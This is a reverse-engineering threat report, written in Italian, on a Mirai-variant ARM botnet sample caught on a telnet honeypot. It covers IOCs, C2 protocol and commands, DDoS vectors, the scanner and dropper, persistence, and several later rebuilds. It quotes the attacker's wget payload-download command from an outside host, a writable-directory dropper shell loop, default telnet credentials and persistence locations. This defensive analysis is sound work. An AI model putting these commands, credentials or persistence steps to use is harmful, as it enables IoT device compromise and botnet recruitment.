# Detailed Reverse Engineering Report — `b741717cf459434a_arm7.elf` (`wowowcow.dns.army`)

## 1. Sommario Esecutivo
- **Famiglia**: Variante custom avanzata di **Mirai IoT Botnet** (`clang 18.1.6` / `zig-bootstrap` + `musl libc`, statico, stripped)
- **File**: `b741717cf459434a_arm7.elf` (`275.860 B`, `ELF 32-bit LSB ARM EABI5 hard-float`, non packato UPX)
- **SHA-256**: `b741717cf459434a4eda585e196036d01d118ca44ac9979d1767e9a9c7cd5842`
- **Cattura**: `2026-12-05T19:26:18.245Z` su honeypot `telnet` (`root`) da `77.239.124.166`
- **Comando delivery**: `wget -q http://77.239.124.166:8080/bins/arm7 -O .f`
- **Pseudo-C Ghidra**: `decompiled/b741717cf459434a_arm7.c` (`170` funzioni esportate)

## 2. Indicatori di Compromissione (IOC)
| Tipo | Valore | Note |
|---|---|---|
| C2 Domain | `wowowcow.dns.army` | Porta TCP `29527` (`0x7357`), risolto via DNS-over-TCP `8.8.8.8:53` (`A` + `TXT`) |
| C2 / Staging IP | `77.239.124.166` | Fallback IPv4 del C2 (`29527`) + HTTP payload server (`8080`, `GET /bins/%s`) |
| STUN Server | `stun.l.google.com:19302` | Fallback `74.125.250.129`, usato per rilevare IP pubblico del bot |
| Execution Marker | `alone in tokyo` | Stringa di conferma / marker |
| Log / Lock / Spoof | `/var/.lg`, `/var/.%x%x`, `AF_UNIX` abstract lock | Spoofing processo (`argv[0]` + `prctl`): `telnetd`, `udhcpc`, `inetd`, `ntpclient`, `watchdog`, `klogd`, `upnpd`, `dhclient` |
| Persistenza | `/var/spool/cron/crontabs/root`, `/etc/rc.local`, `/etc/inittab`, `/etc/init.d/rcS`, `/etc/profile.d/rc.sh` | Attivabile via comando C2 `type 11` (`FUN_000482dc`) |
| Canale Telnet Scanner | `./.f telnet; echo EXECDONE` | `cp /bin/echo .f 2>/dev/null; echo -ne '...'` o `GET /bins/%s HTTP/1.0` |

## 3. Architettura & Cifratura
1. **Tabella stringhe cifrata (`main` `0x5211c..0x53028`)**:
   - Alloca 61 slot (`calloc(61, 8)` su `DAT_000867ec`, 56 popolati).
   - Non usa il classico XOR `0xdeadbeef` di Mirai per le stringhe di config: usa un cifrario custom **S-box 256B tipo RC4 + LFSR 32-bit (`0xd800a4`) + bit-shuffle** (`FUN_00039a00`, `FUN_00039de0`, `FUN_000398c4`, chiave S-box a `0x39dd0`).
2. **Protocollo C2 cifrato (`0x56edc..0x599bc`)**:
   - Handshake iniziale con magic `0xcafebabe` (`0x57b78`), seguito da scambio chiave (`FUN_000394c0`) che attiva **ChaCha20** (`FUN_00037a50`, `"expand 32-byte k"`).
   - Framing (`FUN_00037454`, `FUN_00038110`): header 8 byte `(u8 type, u8 pad_len, u16be len, u32be hash)` + `64..128 B` padding casuale + payload; integrità verificata con hash custom 64-bit (`FUN_000377ac`, seed `0x5fb1232a`).

## 4. Comandi C2 (`0x586f0..0x599bc`)
- `type 4`: Keepalive / Pong (`c2_send_pkt(..., 4, 0)`)
- `type 5`: Terminazione pulita (ferma i due killer e termina)
- `type 6`: `FUN_00038624` — Avvia attacco DDoS (dual-fork watchdog + worker)
- `type 7`: `FUN_00038460` — Esecuzione comando arbitrario (`<shell> -c <cmd>`)
- `type 8`: Telemetria host (`uname`, `getcwd`, IP locale, `/proc/meminfo`, `/proc/cpuinfo`, IP pubblico STUN)
- `type 9`: `FUN_0003905c` / `FUN_0003911c` — **Reverse shell PTY interattiva** (`/dev/ptmx`, `/dev/pts/%d`)
- `type 10`: `FUN_00038f54` / `FUN_00038c08` — **Proxy / Tunnel TCP** (`select` relay in `FUN_00038930`)
- `type 11`: `FUN_000482dc` — Installazione persistenza (cron, `inittab`, `rc.local`, `rcS`, `profile.d`)

## 5. Moduli DDoS (`PTR_FUN_00015474`, 14 vettori attivi)
| ID | Funzione | Vettore |
|---|---|---|
| `0` | `FUN_00042e6c` | UDP `SOCK_DGRAM` flood (`udpplain`) |
| `1` | `FUN_0004467c` | Raw UDP IP flood |
| `2` | `FUN_0003febc` | Raw TCP SYN flood (header 60B, 20B opzioni TCP) |
| `3` | `FUN_0003cc58` | Raw TCP ACK flood (`0x1050`) |
| `4` | `FUN_00040a08` | Raw TCP SYN flood variante (header 64B, 24B opzioni) |
| `5` | `FUN_0003edd4` | TCP STOMP flood (`connect` + raw `PSH\|ACK` `0x1850`) |
| `6` | `FUN_0003bda4` | IP-in-IP (`proto 4`) UDP flood |
| `7` | `FUN_0003a238` | GRE (`proto 0x2f`) IPv4+UDP flood (`greip`) |
| `8` | `FUN_0003b15c` | Raw ICMP Echo (`type 8`) flood |
| `9` | `FUN_0003e4c0` | TCP `SOCK_STREAM` non-blocking flood (`1024` socket) |
| `10` | `FUN_00041564` | Raw TCP SYN flood con profili opzioni TCP OS randomizzati |
| `11` | `FUN_000454f0` | Valve Source Engine (VSE) UDP flood (`\xff\xff\xff\xffTSource Engine`) |
| `13` | `FUN_00042160` | Spoofed UDP reflection/amplification flood |
| `14` | `FUN_0003da60` | Raw TCP ACK flood variante |

## 6. Scanner Telnet, Dropper & Killer
- **Scanner (`FUN_0004a920`, L13208–17543)**: SYN scan su TCP/23, brute-force con **162 coppie credenziali** (`.rodata 0x15f08..0x16418`, incluse `root:7ujMko0vizxv`, `default:S2fGqNFs`, `admin:Xpon@Olt9417#`, `root:xc3511`), nessun exploit HTTP. Riconosce l'architettura via `/bin/busybox cat /proc/self/exe` (`mips`, `mpsl`, `arm4e`, `arm5e`, `arm7`, `arm64`, `ppc`, `x64`, `x86`).
- **6 Mini-ELF Dropper embedded**: decifrati con chiave Mirai `0xdeadbeef` (`&DAT_00015eba`) per il caricamento hex-echo (`cp /bin/echo .f`) quando `wget`/`curl` non sono disponibili.
- **Killer 1 (`FUN_00047b4c`)**: scansiona `/proc/<pid>` ogni `250 ms` (`SIGKILL` a processi `(deleted)`, senza `PT_LOAD`, o in `/tmp/`, `/var/tmp/`, `/root/`, `/dev/shm/`, `/mnt/`).
- **Killer 2 (`FUN_00048264`)**: termina `wget`, `curl`, `tftp`, `ftp`, `mount`, `chmod`, `socat`, `echo`.
- **Anti-analysis**: controlla percorsi DMI (`VMware,VirtualBox,KVM,Microsoft,QEMU`) e sniffer (`tcpdump,wireshark,tshark,dumpcap`); imposta `/proc/self/oom_score_adj` a `-1000`.

---

## 7. Rebuild v2 — `420a0da33d0530df_arm7.elf` (`2026-12-05T20:27 UTC`)
L'attaccante (`77.239.124.166:8080/bins/arm7`) ha distribuito una nuova build (`278.400 B`, `+2.540 B`, `173` funzioni Ghidra in `decompiled/420a0da33d0530df_arm7.c`, SHA-256 `420a0da33d0530dfe4d5d027b66ceedc6bd2dac0e755fb789a96fa4be27f584b`):

- **Invariati**: C2 (`wowowcow.dns.army:29527` / `77.239.124.166`), ChaCha20, S-box RC4+LFSR, e tutti i vettori DDoS.
- **Novità rilevate dal diff statico**:
  1. **Marker stringa**: `libcow.so` -> `libbird.so`; aggiunta parola `alive` nel dizionario scanner.
  2. **CPU & ARM sub-arch fingerprinting**: nuova `FUN_0005ab68` (`sys_sched_getaffinity`, `r7=0xf2`) per contare i core CPU + ~16 `strstr` su `/proc/cpuinfo` (`Cortex-A5/A7/A8/A9/A15/A17`, `ARM1176`, `ARM926`, `ARM7TDMI`, `XScale`, `v7l/v6l/v5l/v4l`); sostituito `arm4e` con `arm4o`/`arm5o` in `FUN_00051110`.
  3. **Dropper hex-echo più resiliente**: ricerca automatica di una directory scrivibile (`for d in /var /var/tmp /dev /dev/shm /data /etc /mnt /tmp; do [ -w "$d" ] && cd "$d" && break; done; cp /bin/echo .f ...`, `0x15420`).
  4. **Killer self-exclusion & watchdog**: `FUN_000615ec` esclude `/var/.` dal killer `FUN_00046444` (evita di terminare `/var/.f`), ed entrambi i killer (`FUN_00047e84`, `FUN_000484a4`) verificano `getppid() != 1` (`FUN_00063928`) per terminare se il processo padre muore.

---

## 8. Rebuild v3–v5 (`2026-12-05T22:29` – `2026-12-06T02:07 UTC`)
L'operatore (`77.239.124[.]166:8080/bins/arm7`) ha rilasciato **tre ulteriori ricompilazioni** in ~4 ore (stessa toolchain `Clang 18.1.6` / `zig-bootstrap`, stessa S-box RC4+LFSR `0xd800a4`):

| Build | Timestamp (UTC) | Size | SHA-256 | Novità principali |
|---|---|---|---|---|
| **v3** | `2026-12-05 22:29` | `280.140 B` | `07186f4abeacea51df35cea5a621049a1cfdf0e0a718ecdc946103ca5db75698` | Fallback directory scrivibili (`/var` → `/tmp` → `/dev`), `/tmp/.lg`, marker `JOINED` |
| **v4** | `2026-12-06 00:19` | `290.184 B` | `9f425d4a808c6bc791e6bf65d7a6bb9209f489919434abb7b6cf919fe429af1e` | Scansione 16 directory scrivibili (`for d in /tmp /var/tmp ...`), fingerprint ELF via `od -An -tx1 -N24 /bin/busybox` (`A''H_DONE`), `cortex-a8`, killer `/dev/watchdog*` |
| **v5** | `2026-12-06 02:07` | `311.104 B` | `b17fb91f18f121fb218af7f4f6014b1d5e6d6f0ac0781c4269615c7179195919` | **Suite completa di persistenza Linux** (`decompiled/b17fb91f18f121fb_arm7.c`, `31.592` righe): `/var/spool/cron/crontabs` & `/etc/crontabs/root` (`*/10 * * * *`), `/etc/systemd/system` (`Description=system-update`), `/etc/supervisor/conf.d` & `/etc/supervisord.d`, `/etc/init.d/rcS`, `/etc/inittab`, `/etc/profile.d`, `/etc/rc.local`, `/dev/shm/.ofxwd`, `/proc/self/exe` self-copy, watchdog esteso (`/dev/misc/watchdog`, `/dev/watchdog0.wdt`, `/dev/wdt`) |
